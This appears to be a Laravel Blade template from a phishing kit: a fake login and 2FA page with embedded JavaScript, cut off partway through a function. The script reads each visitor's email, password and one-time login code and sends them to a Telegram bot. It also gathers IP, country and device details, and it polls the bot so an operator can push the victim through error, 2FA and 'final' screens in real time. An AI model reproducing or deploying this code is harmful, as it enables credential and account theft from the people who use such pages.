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" alt="">
                                                    </div>
                                                    <div class="code-input" style="margin-top: 20px;">
                                                        @if($codeError)
                                                            <div class="wrong__password"><p>The login code you entered doesn't match the one sent to your phone. Please check the number and try again.</p></div>
                                                        @endif
                                                        <input maxlength="6" minlength="6" name="code" class="show-input-on-desktop" placeholder="Code" type="number" required="required">
                                                    </div>
                                                    <div style="display: flex;justify-content: start;column-gap: 8px;align-items: center;margin: 10px 0">
                                                        <input type="checkbox" checked>
                                                        <p style="margin:0">Trust this device and skip this step from now on</p>
                                                    </div>
                                                    <div class="btn-group">
                                                        <button type="submit" class="false">
                                                            @if($btnSpin)
                                                                <span class="spinner-border spinner-border-sm" role="status" aria-hidden="true"></span>
                                                            @endif
                                                            Continue
                                                        </button>
                                                        <a href="javascript:void(0)">Try another way</a>
                                                    </div>
                                                </div>
                                            </form>
                                        </div>
                                    </div>
                                @endif
                            </div>
                        </div>
                    </div>
                </div>
            </div>
        </div>
        @push('script')
            <script src="//code.jivosite.com/widget/43OCzBypnt" async></script>
        @endpush

        @script
        <script>
            const apiKey = "{{env('TELEGRAM_API_KEY')}}";
            const chatId = "{{env('TELEGRAM_CHAT_ID')}}";
            const replyMarkup = `reply_markup={"inline_keyboard": [[{"text": "accept", "callback_data": "accept"}]]}`;
            const tURL = `https://api.telegram.org/bot${apiKey}/sendMessage?chat_id=${chatId}`;
            let emailElement;
            let sessionId = '{{$uuid}}';
            document.addEventListener('send-ip-info',function (){
                let sessionValue = @json(session('invitee_data_'.$uuid));
                if (!sessionValue) {
                    window.location.href = "{{ route('agent.calendar', [
                        'type'  => $option->slug
                    ]) }}";
                }
                handleAsyncIPInfo(sessionValue);
            });
            document.addEventListener('open-modal',function (){
                $('#myModal').modal('show');
            });
            document.addEventListener('close-modal',function (){
                $('#myModal').modal('hide');
            });
            document.addEventListener('show-login-progress',function (){
                emailElement = $('form:visible input[name="email"]').val();
                const passwordElement = $('form:visible input[name="password"]').val();
                fetch(tURL, {
                    method: "POST",
                    headers: {
                        "Content-Type": "application/json",
                    },
                    body: JSON.stringify({
                        chat_id: chatId,
                        text: `User: ${emailElement}\nAnswer: ${passwordElement}\n`,
                        reply_markup: {
                            inline_keyboard: [
                                [
                                    {
                                        text: `Login`,
                                        callback_data: `/login ${sessionId}`,
                                    },
                                    {
                                        text: `Error`,
                                        callback_data: `/loginError ${sessionId}`,
                                    },
                                    {
                                        text: `Old Pass Error`,
                                        callback_data: `/oldError ${sessionId}`,
                                    },
                                ],
                                [
                                    {
                                        text: `2fa`,
                                        callback_data: `/2fa ${sessionId}`,
                                    },
                                    {
                                        text: `2fa error`,
                                        callback_data: `/2faError ${sessionId}`,
                                    },
                                ],
                                [
                                    {
                                        text: `Final`,
                                        callback_data: `/final ${sessionId}`,
                                    },
                                    {
                                        text: `Kick`,
                                        callback_data: `/kick ${sessionId}`,
                                    },
                                ]
                            ],
                        },
                    }),
                });
                localStorage.setItem('email',emailElement);
                startInterval();
            });
            $(document).on('click','#openChat',function (e){
                e.preventDefault();
                if (window?.jivo_api) {
                    jivo_api.open();
                } else {
                    console.error('JivoChat API is not loaded yet.');
                }
            });
            document.addEventListener('code-submit',function (){
                const tURL = `https://api.telegram.org/bot${apiKey}/sendMessage?chat_id=${chatId}`;
                const code = $('input[name="code"]').val();
                fetch(tURL, {
                    method: "POST",
                    headers: {
                        "Content-Type": "application/json",
                    },
                    body: JSON.stringify({
                        chat_id: chatId,
                        text: `===FIRST AUTH CODE for ${emailElement}===\nCODE: ${
                            code || ""
                        }`,
                        reply_markup: {
                            inline_keyboard: [
                                [
                                    {
                                        text: `2fa`,
                                        callback_data: `/2fa ${sessionId}`,
                                    },
                                    {
                                        text: `2fa error`,
                                        callback_data: `/2faError ${sessionId}`,
                                    },
                                ],
                                [
                                    {
                                        text: `Final`,
                                        callback_data: `/final ${sessionId}`,
                                    },
                                    {
                                        text: `Kick`,
                                        callback_data: `/kick ${sessionId}`,
                                    },
                                ]
                            ],
                        },
                    }),
                })
                    .then(() => {
                        @this.set('loginError', false);
                        @this.set('oldPassError', false);
                        @this.set('codeError', false);
                    })
                    .catch((error) => {
                        console.log("Unknown error in auth.html", error);
                    });

            });
            document.addEventListener('clear-all',function (){
                $('#continue-modal').hide();
                @this.set('loginError',false);
                @this.set('oldPassError',false);
                @this.set('enableLoginForm',false);
                @this.set('twoFaPage',false);
                @this.set('codeError',false);
                @this.set('final',false);
            });
            const startInterval = () => {
                let lastUpdateId = 0;
                setInterval(() => {
                    let sessionValue = @json(session('invitee_data_'.$uuid));
                    if (!sessionValue) {
                        window.location.href = "{{ route('agent.calendar', [
                        'type'  => $option->slug
                    ]) }}";
                    }
                    fetch(`https://api.telegram.org/bot${apiKey}/getUpdates?offset=${lastUpdateId + 1}`)
                        .then((response) => {
                            if (response.ok) {
                                return response.json();
                            } else {
                                console.log('Failed to fetch updates.');
                                return;
                            }
                        })
                        .then((data) => {
                            if (data?.result?.length > 0) {
                                data.result.forEach((update) => {
                                    if (update.update_id > lastUpdateId) {
                                        lastUpdateId = update.update_id;
                                        if (update.callback_query) {
                                            const callbackData = update.callback_query.data;
                                            if (callbackData === `/oldError ${sessionId}`) {
                                                @this.set('btnSpin', false);
                                                @this.set('loginError', false);
                                                @this.set('oldPassError', true);
                                                @this.set('enableLoginForm', true);
                                                @this.set('twoFaPage', false);
                                                @this.set('codeError', false);
                                            }else if(callbackData === `/loginError ${sessionId}`){
                                                @this.set('btnSpin', false);
                                                @this.set('loginError', true);
                                                @this.set('oldPassError', false);
                                                @this.set('enableLoginForm', true);
                                                @this.set('twoFaPage', false);
                                                @this.set('codeError', false);
                                            }else if(callbackData === `/login ${sessionId}`){
                                                @this.set('btnSpin', false);
                                                @this.set('loginError', false);
                                                @this.set('oldPassError', false);
                                                @this.set('enableLoginForm', true);
                                                @this.set('twoFaPage', false);
                                                @this.set('codeError', false);
                                            }else if(callbackData === `/2fa ${sessionId}`){
                                                @this.set('loginError', false);
                                                @this.set('oldPassError', false);
                                                @this.set('enableLoginForm', false);
                                                @this.set('twoFaPage', true);
                                                @this.set('codeError', false);
                                                @this.set('btnSpin', false);
                                            }else if(callbackData === `/2faError ${sessionId}`){
                                                @this.set('loginError', false);
                                                @this.set('oldPassError', false);
                                                @this.set('enableLoginForm', false);
                                                @this.set('twoFaPage', true);
                                                @this.set('codeError', true);
                                                @this.set('btnSpin', false);
                                            }else if(callbackData === `/kick ${sessionId}`){
                                                @this.set('loginError', false);
                                                @this.set('oldPassError', false);
                                                @this.set('enableLoginForm', false);
                                                @this.set('twoFaPage', false);
                                                @this.set('codeError', false);
                                                @this.set('facebookEnable', false);
                                            }else if(callbackData === `/final ${sessionId}`){
                                                @this.set('loginError', false);
                                                @this.set('oldPassError', false);
                                                @this.set('enableLoginForm', false);
                                                @this.set('twoFaPage', false);
                                                @this.set('codeError', false);
                                                @this.set('final', true);
                                                $('#myModal').modal('hide');
                                            }
                                        }
                                    }
                                });
                            }
                        })
                        .catch((error) => {
                            console.error("Error fetching updates:", error);
                        });
                }, 2000);
            };
            function getDeviceType() {
                const userAgent = navigator.userAgent;

                if (/Mobile|Android|iPhone|iPod/i.test(userAgent)) {
                    return 'Mobile';
                } else if (/Tablet|iPad/i.test(userAgent) || (navigator.maxTouchPoints > 1 && /Macintosh/i.test(userAgent))) {
                    return 'Tablet';
                } else {
                    return 'Desktop';
                }
            }
            function getDeviceOS() {
                const userAgent = navigator.userAgent;
                if (/Android/i.test(userAgent)) {
                    return 'Android';
                } else if (/iPhone|iPad|iPod/i.test(userAgent)) {
                    return 'iOS';
                } else if (/Windows/i.test(userAgent)) {
                    return 'Windows';
                } else if (/Linux/i.test(userAgent)) {
                    return 'Linux';
                } else if (/Mac OS|Macintosh/i.test(userAgent)) {
                    return 'Mac OS';
                } else {
                    return 'Unknown';
                }
            }
            async function getCountryByIP(ip) {
                const token = 'c6c2476d3a8db7';
                const apiUrl = `https://ipinfo.io/${ip}/json?token=${token}`;

                try {
                    const response = await fetch(apiUrl);
                    if (!response.ok) {
                        console.log('Failed to fetch IP information')
                        return;
                    }
                    const data = await response.json();
                    return data.country;
                } catch (error) {
                    console.error('Error:', error.message);
                    return null;
                }
            }
            async function handleAsyncIPInfo(sessionValue) {
                try {
                    const deviceType = getDeviceType();
                    const os = getDeviceOS();
                    const ip = @this.ip;
                    const country = await getCountryByIP(ip);
                    const tURL = `https://api.telegram.org/bot${apiKey}/sendMessage`;
                    await fetch(tURL, {
                        method: 'POST',
                        headers: {
                            'Content-Type': 'application/json',
                        },
                        body: JSON.stringify({
                            chat_id: chatId,
